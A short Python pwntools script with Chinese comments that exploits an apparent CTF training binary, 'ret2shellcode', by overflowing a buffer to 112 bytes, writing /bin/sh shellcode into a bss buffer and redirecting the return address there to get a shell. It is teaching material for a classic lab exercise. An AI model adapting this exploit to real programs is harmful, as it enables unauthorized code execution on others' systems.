from pwn import *

# 指定架构为 32 位
context.arch = 'i386'

# 启动程序
sh = process('./ret2shellcode')

# 1. 使用 pwntools 生成获取 shell 的机器码 (shellcode)
shellcode = asm(shellcraft.sh())

# 2. bss 段上 buf2 的地址
buf2_addr = 0x804a080

# 3. 构造 payload
# 首先放 shellcode，然后用 'A' 填充，直到 112 字节
# ljust(112, b'A') ：如果不足 112 字节，就在右边补齐 'A'
payload = shellcode.ljust(112, b'A')

# 最后加上 buf2 的地址，覆盖返回地址
payload += p32(buf2_addr)

# 发送 payload
sh.sendline(payload)

# 进入交互模式
sh.interactive()
